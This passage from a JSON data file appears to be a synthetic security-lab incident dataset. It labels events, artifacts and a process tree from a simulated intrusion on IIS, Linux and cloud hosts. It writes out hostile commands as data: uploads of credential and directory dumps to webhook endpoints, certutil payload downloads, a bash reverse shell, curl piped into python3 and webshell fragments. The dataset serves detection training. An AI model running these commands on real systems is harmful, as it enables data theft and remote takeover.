   "host": "LNX-OA-LAB-02",
   "user": "weaver",
   "process": "curl",
   "parent": "sh",
   "pid": 4520,
   "ppid": 4502,
   "command": "curl -s -F file=@/tmp/.cache/ldap_dump.ldif https://ntfy.sh/artex-7c1e",
   "severity": "critical",
   "sha256": "",
   "md5": "",
   "srcIp": "10.20.30.22",
   "dstIp": "",
   "domain": "ntfy.sh",
   "url": "https://ntfy.sh/artex-7c1e",
   "file": "ldap_dump.ldif",
   "path": "/tmp/.cache/ldap_dump.ldif",
   "registry": "",
   "mutex": "",
   "port": 443,
   "protocol": "HTTPS",
   "reason": "LDAP dump pushed to ntfy.sh artex topic",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-11",
   "dataset": "incident",
   "scenario": "artex-exfil",
   "type": "process",
   "timestamp": "2026-11-11T03:07:02Z",
   "host": "WIN-IIS-LAB-01",
   "user": "IIS APPPOOL\\DefaultAppPool",
   "process": "powershell.exe",
   "parent": "w3wp.exe",
   "pid": 7210,
   "ppid": 3380,
   "command": "powershell.exe -c Invoke-RestMethod -Method Post -InFile C:\\Windows\\Temp\\laps.txt -Uri https://webhook.site/00000000-0000-4000-8000-000000000000",
   "severity": "high",
   "sha256": "",
   "md5": "",
   "srcIp": "",
   "dstIp": "",
   "domain": "webhook.site",
   "url": "https://webhook.site/00000000-0000-4000-8000-000000000000",
   "file": "laps.txt",
   "path": "C:\\Windows\\Temp\\laps.txt",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "IIS worker PowerShell upload to webhook.site",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-12",
   "dataset": "incident",
   "scenario": "artex-ioc",
   "type": "network",
   "timestamp": "2026-11-11T02:17:40Z",
   "host": "WIN-IIS-LAB-01",
   "user": "IIS APPPOOL\\DefaultAppPool",
   "process": "certutil.exe",
   "parent": "cmd.exe",
   "pid": 7044,
   "ppid": 7020,
   "command": "certutil -urlcache -split -f http://103.140.154.152:8080/by.exe C:\\ProgramData\\by.exe",
   "severity": "critical",
   "sha256": "",
   "md5": "",
   "srcIp": "10.20.30.15",
   "dstIp": "103.140.154.152",
   "domain": "",
   "url": "http://103.140.154.152:8080/by.exe",
   "file": "by.exe",
   "path": "C:\\ProgramData\\by.exe",
   "registry": "",
   "mutex": "",
   "port": 8080,
   "protocol": "HTTP",
   "reason": "Download from 103.140.154.152 (StagingC2-High)",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-13",
   "dataset": "incident",
   "scenario": "artex-ioc",
   "type": "network",
   "timestamp": "2026-11-11T02:06:02Z",
   "host": "LNX-OA-LAB-02",
   "user": "weaver",
   "process": "bash",
   "parent": "java",
   "pid": 4502,
   "ppid": 1880,
   "command": "bash -c \"bash -i >& /dev/tcp/154.197.141.246/8889 0>&1\"",
   "severity": "critical",
   "sha256": "",
   "md5": "",
   "srcIp": "10.20.30.22",
   "dstIp": "154.197.141.246",
   "domain": "",
   "url": "",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": 8889,
   "protocol": "TCP",
   "reason": "Outbound to 154.197.141.246:8889 (StagingC2-High)",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-14",
   "dataset": "incident",
   "scenario": "artex-ioc",
   "type": "network",
   "timestamp": "2026-11-11T01:40:02Z",
   "host": "LNX-OA-LAB-02",
   "user": "weaver",
   "process": "java",
   "parent": "systemd",
   "pid": 1880,
   "ppid": 1,
   "command": "InboundConnectionAccepted 45.87.53.6 -> :8080",
   "severity": "medium",
   "sha256": "",
   "md5": "",
   "srcIp": "45.87.53.6",
   "dstIp": "10.20.30.22",
   "domain": "",
   "url": "",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": 8080,
   "protocol": "HTTP",
   "reason": "Inbound from 45.87.53.6 (Artex-Medium)",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-15",
   "dataset": "incident",
   "scenario": "artex-ioc",
   "type": "file",
   "timestamp": "2026-11-11T02:14:30Z",
   "host": "WIN-IIS-LAB-01",
   "user": "IIS APPPOOL\\DefaultAppPool",
   "process": "w3wp.exe",
   "parent": "svchost.exe",
   "pid": 3380,
   "ppid": 1210,
   "command": "FileCreated C:\\inetpub\\wwwroot\\0b.aspx",
   "severity": "critical",
   "sha256": "",
   "md5": "1f8919d7e2fbff3ec678934d6d633c37",
   "srcIp": "",
   "dstIp": "",
   "domain": "",
   "url": "",
   "file": "0b.aspx",
   "path": "C:\\inetpub\\wwwroot\\0b.aspx",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "MD5 matches reported 0b.aspx (BLUEBEAM ASP.NET)",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-16",
   "dataset": "incident",
   "scenario": "artex-webshell-drop",
   "type": "file",
   "timestamp": "2026-11-11T01:58:44Z",
   "host": "LNX-OA-LAB-02",
   "user": "mysql",
   "process": "mysqld",
   "parent": "systemd",
   "pid": 1102,
   "ppid": 1,
   "command": "FileCreated /app/weaver/ecology/i1279_808615.jsp",
   "severity": "critical",
   "sha256": "",
   "md5": "",
   "srcIp": "",
   "dstIp": "",
   "domain": "",
   "url": "",
   "file": "i1279_808615.jsp",
   "path": "/app/weaver/ecology/i1279_808615.jsp",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "DB engine wrote a JSP (general-log poisoning)",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-17",
   "dataset": "incident",
   "scenario": "artex-webshell-drop",
   "type": "file",
   "timestamp": "2026-11-11T02:14:30Z",
   "host": "WIN-IIS-LAB-01",
   "user": "IIS APPPOOL\\DefaultAppPool",
   "process": "w3wp.exe",
   "parent": "svchost.exe",
   "pid": 3380,
   "ppid": 1210,
   "command": "FileCreated C:\\inetpub\\wwwroot\\media\\gallery\\gallery_261_Pic.aspx",
   "severity": "high",
   "sha256": "",
   "md5": "3f159d0ac03bc46eaab64019b80c8ada",
   "srcIp": "",
   "dstIp": "",
   "domain": "",
   "url": "",
   "file": "gallery_261_Pic.aspx",
   "path": "C:\\inetpub\\wwwroot\\media\\gallery\\gallery_261_Pic.aspx",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "Web process wrote script into media/gallery path (reported name)",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-18",
   "dataset": "incident",
   "scenario": "artex-webshell-drop",
   "type": "file",
   "timestamp": "2026-11-11T02:19:11Z",
   "host": "WIN-IIS-LAB-01",
   "user": "IIS APPPOOL\\DefaultAppPool",
   "process": "certutil.exe",
   "parent": "cmd.exe",
   "pid": 7060,
   "ppid": 7020,
   "command": "certutil -urlcache -split -f http://103.140.154.152:8080/rgmsr.txt C:\\inetpub\\wwwroot\\SIMCardFiles\\rgmsr.aspx",
   "severity": "high",
   "sha256": "",
   "md5": "d1df6ac32001f9c5bb339cf209d18732",
   "srcIp": "",
   "dstIp": "103.140.154.152",
   "domain": "",
   "url": "http://103.140.154.152:8080/rgmsr.txt",
   "file": "rgmsr.aspx",
   "path": "C:\\inetpub\\wwwroot\\SIMCardFiles\\rgmsr.aspx",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "Reported webshell name written into SIMCardFiles",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-19",
   "dataset": "incident",
   "scenario": "artex-wrapper",
   "type": "process",
   "timestamp": "2026-11-11T02:16:12Z",
   "host": "WIN-IIS-LAB-01",
   "user": "IIS APPPOOL\\DefaultAppPool",
   "process": "cmd.exe",
   "parent": "w3wp.exe",
   "pid": 7020,
   "ppid": 3380,
   "command": "cmd /c cd /d \"C:\\inetpub\\wwwroot\\media\\gallery\" & whoami /priv & echo 5522ec0c9b6c & cd & echo 09d8c8f0",
   "severity": "critical",
   "sha256": "",
   "md5": "",
   "srcIp": "",
   "dstIp": "",
   "domain": "",
   "url": "",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "BLUEBEAM wrapper (Windows) around whoami /priv",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-20",
   "dataset": "incident",
   "scenario": "artex-wrapper",
   "type": "process",
   "timestamp": "2026-11-11T02:01:12Z",
   "host": "LNX-OA-LAB-02",
   "user": "weaver",
   "process": "sh",
   "parent": "java",
   "pid": 4410,
   "ppid": 1880,
   "command": "/bin/sh -c cd \"/app/weaver/ecology\";id;echo 5522ec0c9b6c;pwd;echo 09d8c8f0",
   "severity": "high",
   "sha256": "",
   "md5": "",
   "srcIp": "",
   "dstIp": "",
   "domain": "",
   "url": "",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "BLUEBEAM wrapper (Linux) around id",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-21",
   "dataset": "incident",
   "scenario": "artex-privesc",
   "type": "process",
   "timestamp": "2026-11-11T02:18:05Z",
   "host": "WIN-IIS-LAB-01",
   "user": "IIS APPPOOL\\DefaultAppPool",
   "process": "start.exe",
   "parent": "cmd.exe",
   "pid": 7101,
   "ppid": 7020,
   "command": "C:\\ProgramData\\start.exe -t * -p cmd.exe -l 1337 -a \"/c whoami\"",
   "severity": "high",
   "sha256": "",
   "md5": "",
   "srcIp": "",
   "dstIp": "",
   "domain": "",
   "url": "",
   "file": "start.exe",
   "path": "C:\\ProgramData\\start.exe",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "JayPotato-style command line from ProgramData",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-22",
   "dataset": "incident",
   "scenario": "artex-privesc",
   "type": "process",
   "timestamp": "2026-11-11T02:18:07Z",
   "host": "WIN-IIS-LAB-01",
   "user": "NT AUTHORITY\\SYSTEM",
   "process": "whoami.exe",
   "parent": "start.exe",
   "pid": 7130,
   "ppid": 7101,
   "command": "whoami",
   "severity": "critical",
   "sha256": "",
   "md5": "",
   "srcIp": "",
   "dstIp": "",
   "domain": "",
   "url": "",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "SYSTEM shell under an IIS app-pool lineage (token impersonation)",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-23",
   "dataset": "incident",
   "scenario": "artex-privesc",
   "type": "process",
   "timestamp": "2026-11-11T02:05:30Z",
   "host": "LNX-OA-LAB-02",
   "user": "weaver",
   "process": "sh",
   "parent": "java",
   "pid": 4455,
   "ppid": 1880,
   "command": "sh -c curl -s http://203.0.113.77/copy_fail_exp.py | python3",
   "severity": "critical",
   "sha256": "",
   "md5": "",
   "srcIp": "",
   "dstIp": "203.0.113.77",
   "domain": "",
   "url": "http://203.0.113.77/copy_fail_exp.py",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "CVE-2026-31431 PoC piped from curl into python3",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-24",
   "dataset": "incident",
   "scenario": "artex-edge",
   "type": "web",
   "timestamp": "2026-11-11T01:40:02Z",
   "host": "LNX-OA-LAB-02",
   "user": "-",
   "process": "java",
   "parent": "resin",
   "pid": 1880,
   "ppid": 1,
   "command": "POST /api/hrm/login/checkLogin x42 in 10m",
   "severity": "medium",
   "sha256": "",
   "md5": "",
   "srcIp": "45.87.53.6",
   "dstIp": "10.20.30.22",
   "domain": "",
   "url": "/api/hrm/login/checkLogin",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": 8080,
   "protocol": "HTTP",
   "reason": "Weaver checkLogin spray burst",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-25",
   "dataset": "incident",
   "scenario": "artex-edge",
   "type": "web",
   "timestamp": "2026-11-11T01:52:19Z",
   "host": "LNX-OA-LAB-02",
   "user": "-",
   "process": "java",
   "parent": "resin",
   "pid": 1880,
   "ppid": 1,
   "command": "GET /api/cube/form/checkVsql?sql=... 200",
   "severity": "high",
   "sha256": "",
   "md5": "",
   "srcIp": "45.152.64.65",
   "dstIp": "10.20.30.22",
   "domain": "",
   "url": "/api/cube/form/checkVsql",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": 8080,
   "protocol": "HTTP",
   "reason": "Weaver checkVsql SQLi probe",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-26",
   "dataset": "incident",
   "scenario": "artex-edge",
   "type": "web",
   "timestamp": "2026-11-11T02:01:10Z",
   "host": "LNX-OA-LAB-02",
   "user": "-",
   "process": "java",
   "parent": "resin",
   "pid": 1880,
   "ppid": 1,
   "command": "GET /i1279_808615.jsp?t=a91f3c&m=sql 200",
   "severity": "critical",
   "sha256": "",
   "md5": "",
   "srcIp": "103.140.154.152",
   "dstIp": "10.20.30.22",
   "domain": "",
   "url": "/i1279_808615.jsp?t=a91f3c&m=sql",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": 8080,
   "protocol": "HTTP",
   "reason": "JSP webshell t/m params from staging IP",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-27",
   "dataset": "incident",
   "scenario": "artex-edge",
   "type": "web",
   "timestamp": "2026-11-11T22:10:00Z",
   "host": "lab-app-0000.scm.azurewebsites.net",
   "user": "-",
   "process": "Kudu",
   "parent": "w3wp.exe",
   "pid": 900,
   "ppid": 1,
   "command": "POST /api/command UA=python-requests/2.31.0 200",
   "severity": "critical",
   "sha256": "",
   "md5": "",
   "srcIp": "116.206.125.116",
   "dstIp": "",
   "domain": "",
   "url": "/api/command",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": 443,
   "protocol": "HTTPS",
   "reason": "Scripted Kudu command API use from staging IP",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-28",
   "dataset": "incident",
   "scenario": "artex-edge",
   "type": "web",
   "timestamp": "2026-11-10T19:44:12Z",
   "host": "WIN-IIS-LAB-01",
   "user": "-",
   "process": "w3wp.exe",
   "parent": "svchost.exe",
   "pid": 3380,
   "ppid": 1210,
   "command": "GET /nuclei.svg 404",
   "severity": "high",
   "sha256": "",
   "md5": "",
   "srcIp": "91.92.242.3",
   "dstIp": "10.20.30.15",
   "domain": "",
   "url": "/nuclei.svg",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": 443,
   "protocol": "HTTPS",
   "reason": "ARTEX probe marker (nuclei.svg)",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-29",
   "dataset": "incident",
   "scenario": "artex-cloud",
   "type": "cloud",
   "timestamp": "2026-11-11T23:05:33Z",
   "host": "aws:000000000000",
   "user": "arn:aws:iam::000000000000:user/lab-deployer",
   "process": "Boto3/1.34.12",
   "parent": "python",
   "pid": null,
   "ppid": null,
   "command": "CreateDeployment revision=s3://lab-bucket/recon_probe_3fa9c2d1.zip",
   "severity": "high",
   "sha256": "",
   "md5": "",
   "srcIp": "139.84.132.91",
   "dstIp": "",
   "domain": "",
   "url": "",
   "file": "recon_probe_3fa9c2d1.zip",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "CodeDeploy deployment with ARTEX-style probe archive",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-30",
   "dataset": "incident",
   "scenario": "artex-cloud",
   "type": "cloud",
   "timestamp": "2026-11-11T23:07:02Z",
   "host": "aws:000000000000",
   "user": "arn:aws:iam::000000000000:user/lab-deployer",
   "process": "Boto3/1.34.12",
   "parent": "python",
   "pid": null,
   "ppid": null,
   "command": "RunInstances ImageId=ami-0661cce2d6259c605 ErrorCode=Client.DryRunOperation",
   "severity": "high",
   "sha256": "",
   "md5": "",
   "srcIp": "139.84.132.91",
   "dstIp": "",
   "domain": "",
   "url": "",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "EC2 DryRun with reported AMI",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-31",
   "dataset": "incident",
   "scenario": "artex-cloud",
   "type": "cloud",
   "timestamp": "2026-11-11T22:31:45Z",
   "host": "azure:lab-subscription",
   "user": "lab-sp-app",
   "process": "azure-mgmt-storage (python)",
   "parent": "python",
   "pid": null,
   "ppid": null,
   "command": "MICROSOFT.STORAGE/STORAGEACCOUNTS/LISTKEYS/ACTION on stlabdata01",
   "severity": "medium",
   "sha256": "",
   "md5": "",
   "srcIp": "188.253.121.53",
   "dstIp": "",
   "domain": "",
   "url": "",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "Storage ListKeys by app identity from a first-seen IP",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-32",
   "dataset": "incident",
   "scenario": "artex-cloud",
   "type": "cloud",
   "timestamp": "2026-11-11T22:40:12Z",
   "host": "sql-lab-01.database.windows.net",
   "user": "lab_sql_admin",
   "process": "pyodbc",
   "parent": "python",
   "pid": null,
   "ppid": null,
   "command": "DROP DATABASE SCOPED CREDENTIAL LabScopedCred",
   "severity": "high",
   "sha256": "",
   "md5": "",
   "srcIp": "188.253.121.53",
   "dstIp": "",
   "domain": "",
   "url": "",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "Database scoped credential dropped via Python client",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-33",
   "dataset": "incident",
   "scenario": "artex-ad",
   "type": "authentication",
   "timestamp": "2026-11-11T03:24:40Z",
   "host": "DC-LAB-01",
   "user": "-",
   "process": "kdc",
   "parent": "lsass.exe",
   "pid": null,
   "ppid": null,
   "command": "4768 Status=0x6 x34 in 10m (users incl. esxi, vcenter, backup)",
   "severity": "high",
   "sha256": "",
   "md5": "",
   "srcIp": "10.20.30.15",
   "dstIp": "10.20.30.5",
   "domain": "",
   "url": "",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": 88,
   "protocol": "Kerberos",
   "reason": "Kerberos 0x6 burst from the SQL server",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-34",
   "dataset": "incident",
   "scenario": "artex-ad",
   "type": "directory",
   "timestamp": "2026-11-11T03:18:02Z",
   "host": "WIN-IIS-LAB-01",
   "user": "NT SERVICE\\MSSQLSERVER",
   "process": "sqlservr.exe",
   "parent": "services.exe",
   "pid": 2140,
   "ppid": 640,
   "command": "4798 local group membership enumerated (Administrators, Remote Desktop Users)",
   "severity": "high",
   "sha256": "",
   "md5": "",
   "srcIp": "",
   "dstIp": "",
   "domain": "",
   "url": "",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "4798 local group enumeration by SQL service",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-35",
   "dataset": "incident",
   "scenario": "artex-ad",
   "type": "process",
   "timestamp": "2026-11-11T03:20:10Z",
   "host": "WIN-IIS-LAB-01",
   "user": "NT SERVICE\\MSSQLSERVER",
   "process": "nltest.exe",
   "parent": "cmd.exe",
   "pid": 6701,
   "ppid": 6690,
   "command": "nltest /domain_trusts /all_trusts",
   "severity": "high",
   "sha256": "",
   "md5": "",
   "srcIp": "",
   "dstIp": "",
   "domain": "",
   "url": "",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": "",
   "protocol": "",
   "reason": "AD recon LOLBin under sqlservr lineage",
   "verdict": "malicious"
  },
  {
   "id": "artex-evt-36",
   "dataset": "incident",
   "scenario": "artex-ad",
   "type": "network",
   "timestamp": "2026-11-11T03:31:00Z",
   "host": "WIN-IIS-LAB-01",
   "user": "NT SERVICE\\MSSQLSERVER",
   "process": "powershell.exe",
   "parent": "cmd.exe",
   "pid": 6720,
   "ppid": 6690,
   "command": "41 distinct private hosts on TCP/445 in 10m",
   "severity": "medium",
   "sha256": "",
   "md5": "",
   "srcIp": "10.20.30.15",
   "dstIp": "",
   "domain": "",
   "url": "",
   "file": "",
   "path": "",
   "registry": "",
   "mutex": "",
   "port": 445,
   "protocol": "SMB",
   "reason": "Internal SMB/445 sweep",
   "verdict": "malicious"
  }
 ],
 "artifacts": [
  {
   "id": "art-artex-hash",
   "scenario": "artex-ioc",
   "name": "reported-001eb437.bin",
   "path": "/evidence/artex/reported-001eb437.bin",
   "size": 48211,
   "sha256": "001eb437c20805fb94e8e7014c019318f0f3186bc0cd2ea3508245aafbf0c248",
   "md5": "",
   "signature": "unsigned",
   "created": "2026-11-11T02:20:00Z",
   "content": "Hash-only record for a reported file; content intentionally not reproduced."
  },
  {
   "id": "art-artex-intent",
   "scenario": "artex-markers",
   "name": "i3301_381c02c9.ps1",
   "path": "D:\\home\\site\\wwwroot\\i3301_381c02c9.ps1",
   "size": 3120,
   "sha256": "",
   "md5": "",
   "signature": "unsigned",
   "created": "2026-11-11T22:10:05Z",
   "content": "param($QF,$OF) Invoke-Sqlcmd -InputFile $QF | Out-File $OF ; irm https://ntfy.sh/artex-7c1e -Method Post -Body \"HELLO1298_TEST_041923\" ; \"SQLPWN WROTE\" (synthetic)"
  },
  {
   "id": "art-artex-bluebeam",
   "scenario": "artex-wrapper",
   "name": "bash_history (www service account)",
   "path": "memory://LNX-OA-LAB-02/4410",
   "size": 2048,
   "sha256": "",
   "md5": "",
   "signature": "n/a",
   "created": "2026-11-11T02:06:10Z",
   "content": "cd \"/app/weaver/ecology\";id;echo 5522ec0c9b6c;pwd;echo 09d8c8f0 ; bash -i >& /dev/tcp/154.197.141.246/8889 0>&1 ; curl -s http://203.0.113.77/copy_fail_exp.py | python3 (synthetic)"
  },
  {
   "id": "art-artex-aspx",
   "scenario": "artex-webshell-drop",
   "name": "gallery_261_Pic.aspx",
   "path": "C:\\inetpub\\wwwroot\\media\\gallery\\gallery_261_Pic.aspx",
   "size": 1870,
   "sha256": "",
   "md5": "3f159d0ac03bc46eaab64019b80c8ada",
   "signature": "unsigned",
   "created": "2026-11-11T02:14:30Z",
   "content": "<%@ Page Language=\"C#\" %> AppDomain.CurrentDomain.GetAssemblies System.Diagnostics.Process Request.Form (synthetic structure only)"
  },
  {
   "id": "art-artex-jsp",
   "scenario": "artex-webshell-drop",
   "name": "i1279_808615.jsp",
   "path": "/app/weaver/ecology/i1279_808615.jsp",
   "size": 96211,
   "sha256": "",
   "md5": "",
   "signature": "n/a",
   "created": "2026-11-11T01:58:44Z",
   "content": "/usr/sbin/mysqld, Version: 8.0. started with: Tcp port: 3306  Unix socket: /var/run/mysqld/mysqld.sock Time Id Command Argument <% request.getParameter(\"t\") getRuntime %> (synthetic structure only)"
  }
 ],
 "investigations": {
  "artex-win": {
   "id": "inv-artex-win",
   "title": "ARTEX-driven intrusion — IIS / SQL Server host",
   "hosts": [
    "WIN-IIS-LAB-01"
   ],
   "triggerProcess": "aw-sqlcmd",
   "triggerEvent": "awt-6",
   "processes": [
    {
     "id": "aw-sql",
     "host": "WIN-IIS-LAB-01",
     "pid": 2140,
     "ppid": 640,
     "parentId": null,
     "name": "sqlservr.exe",
     "path": "C:\\Program Files\\Microsoft SQL Server\\MSSQL16.MSSQLSERVER\\MSSQL\\Binn\\sqlservr.exe",
     "command": "\"sqlservr.exe\" -sMSSQLSERVER",
     "user": "NT SERVICE\\MSSQLSERVER",
     "created": "2026-11-01T00:00:12Z",
     "sha256": "a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1a1",
     "integrity": "System",
     "signature": "Signed: Microsoft",
     "classification": "legitimate"
    },
    {
     "id": "aw-sqlcmd",
     "host": "WIN-IIS-LAB-01",
     "pid": 6612,
     "ppid": 2140,
     "parentId": "aw-sql",
     "name": "cmd.exe",
     "path": "C:\\Windows\\System32\\cmd.exe",
     "command": "cmd.exe /c curl -s -d @C:\\Windows\\Temp\\i4471_3fa9c2.out https://ntfy.sh/artex-7c1e",
     "user": "NT SERVICE\\MSSQLSERVER",
     "created": "2026-11-11T03:02:51Z",
     "sha256": "a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2",
     "integrity": "High",
     "signature": "Signed: Microsoft",
     "classification": "trigger"
    },
    {
     "id": "aw-curl",
     "host": "WIN-IIS-LAB-01",
     "pid": 6640,
     "ppid": 6612,
     "parentId": "aw-sqlcmd",
     "name": "curl.exe",
     "path": "C:\\Windows\\System32\\curl.exe",
     "command": "curl.exe -X POST --data-binary @C:\\Windows\\Temp\\ebx_chunk1.csv https://webhook.site/00000000-0000-4000-8000-000000000000",
     "user": "NT SERVICE\\MSSQLSERVER",
     "created": "2026-11-11T03:05:30Z",
     "sha256": "a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3a3",
     "integrity": "High",
     "signature": "Signed: Microsoft",
     "classification": "suspicious"
    },
    {
     "id": "aw-cmd2",
     "host": "WIN-IIS-LAB-01",
     "pid": 6690,
     "ppid": 2140,
     "parentId": "aw-sql",
     "name": "cmd.exe",
     "path": "C:\\Windows\\System32\\cmd.exe",
     "command": "cmd.exe /c nltest /domain_trusts /all_trusts",
     "user": "NT SERVICE\\MSSQLSERVER",
     "created": "2026-11-11T03:20:09Z",
     "sha256": "a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2",
     "integrity": "High",
     "signature": "Signed: Microsoft",
     "classification": "suspicious"
    },
    {
     "id": "aw-nltest",
     "host": "WIN-IIS-LAB-01",
     "pid": 6701,
     "ppid": 6690,
     "parentId": "aw-cmd2",
     "name": "nltest.exe",
     "path": "C:\\Windows\\System32\\nltest.exe",
     "command": "nltest /domain_trusts /all_trusts",
     "user": "NT SERVICE\\MSSQLSERVER",
     "created": "2026-11-11T03:20:10Z",
     "sha256": "a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4a4",
     "integrity": "High",
     "signature": "Signed: Microsoft",
     "classification": "suspicious"
    },
    {
     "id": "aw-w3wp",
     "host": "WIN-IIS-LAB-01",
     "pid": 3380,
     "ppid": 1210,
     "parentId": null,
     "name": "w3wp.exe",
     "path": "C:\\Windows\\System32\\inetsrv\\w3wp.exe",
     "command": "w3wp.exe -ap \"DefaultAppPool\"",
     "user": "IIS APPPOOL\\DefaultAppPool",
     "created": "2026-11-10T08:00:00Z",
     "sha256": "a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5a5",
     "integrity": "High",
     "signature": "Signed: Microsoft",
     "classification": "legitimate"
    },
    {
     "id": "aw-cmd3",
     "host": "WIN-IIS-LAB-01",
     "pid": 7020,
     "ppid": 3380,
     "parentId": "aw-w3wp",
     "name": "cmd.exe",
     "path": "C:\\Windows\\System32\\cmd.exe",
     "command": "cmd /c cd /d \"C:\\inetpub\\wwwroot\\media\\gallery\" & whoami /priv & echo 5522ec0c9b6c & cd & echo 09d8c8f0",
     "user": "IIS APPPOOL\\DefaultAppPool",
     "created": "2026-11-11T02:16:12Z",
     "sha256": "a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2a2",
     "integrity": "High",
     "signature": "Signed: Microsoft",
     "classification": "suspicious"
    },
    {
     "id": "aw-certutil",
     "host": "WIN-IIS-LAB-01",
     "pid": 7044,
     "ppid": 7020,
     "parentId": "aw-cmd3",
     "name": "certutil.exe",
     "path": "C:\\Windows\\System32\\certutil.exe",
     "command": "certutil -urlcache -split -f http://103.140.154.152:8080/by.exe C:\\ProgramData\\by.exe",
     "user": "IIS APPPOOL\\DefaultAppPool",
     "created": "2026-11-11T02:17:40Z",
     "sha256": "a6a6a6a6a6a6a6a6a6a6a6a6a6a6a6a6a6a6a6a6a6a6a6a6a6a6a6a6a6a6a6a6",
     "integrity": "High",
     "signature": "Signed: Microsoft",
     "classification": "suspicious"
    },
    {
     "id": "aw-start",
     "host": "WIN-IIS-LAB-01",
     "pid": 7101,
     "ppid": 7020,
     "parentId": "aw-cmd3",
     "name": "start.exe",
     "path": "C:\\ProgramData\\start.exe",
     "command": "C:\\ProgramData\\start.exe -t * -p cmd.exe -l 1337 -a \"/c whoami\"",
     "user": "IIS APPPOOL\\DefaultAppPool",
     "created": "2026-11-11T02:18:05Z",
     "sha256": "a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7a7",
     "integrity": "High",
     "signature": "Unsigned (synthetic)",
     "classification": "suspicious"
    },
    {
     "id": "aw-sys",
     "host": "WIN-IIS-LAB-01",
     "pid": 7130,
     "ppid": 7101,
     "parentId": "aw-start",
     "name": "whoami.exe",
     "path": "C:\\Windows\\System32\\whoami.exe",
     "command": "whoami",
     "user": "NT AUTHORITY\\SYSTEM",
     "created": "2026-11-11T02:18:07Z",
     "sha256": "a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8a8",
     "integrity": "System",
     "signature": "Signed: Microsoft",
     "classification": "suspicious"
    }
   ],
   "timeline": [
    {
     "id": "awt-1",
     "timestamp": "2026-11-11T02:14:02Z",
     "category": "network",
     "host": "WIN-IIS-LAB-01",
     "processId": "aw-w3wp",
     "summary": "Request from staging IP reaches IIS",
     "details": "Synthetic inbound request from a high-tier staging address precedes the file drop.",
     "techniqueId": "T1190",
     "severity": "high",
     "iocIds": [
      "ioc-ax-stg"
     ]
    },
    {
     "id": "awt-2",
     "timestamp": "2026-11-11T02:14:30Z",
     "category": "file",
     "host": "WIN-IIS-LAB-01",
     "processId": "aw-w3wp",
     "summary": "ASPX written into media/gallery",
     "details": "w3wp.exe created gallery_261_Pic.aspx; MD5 matches a reported webshell.",
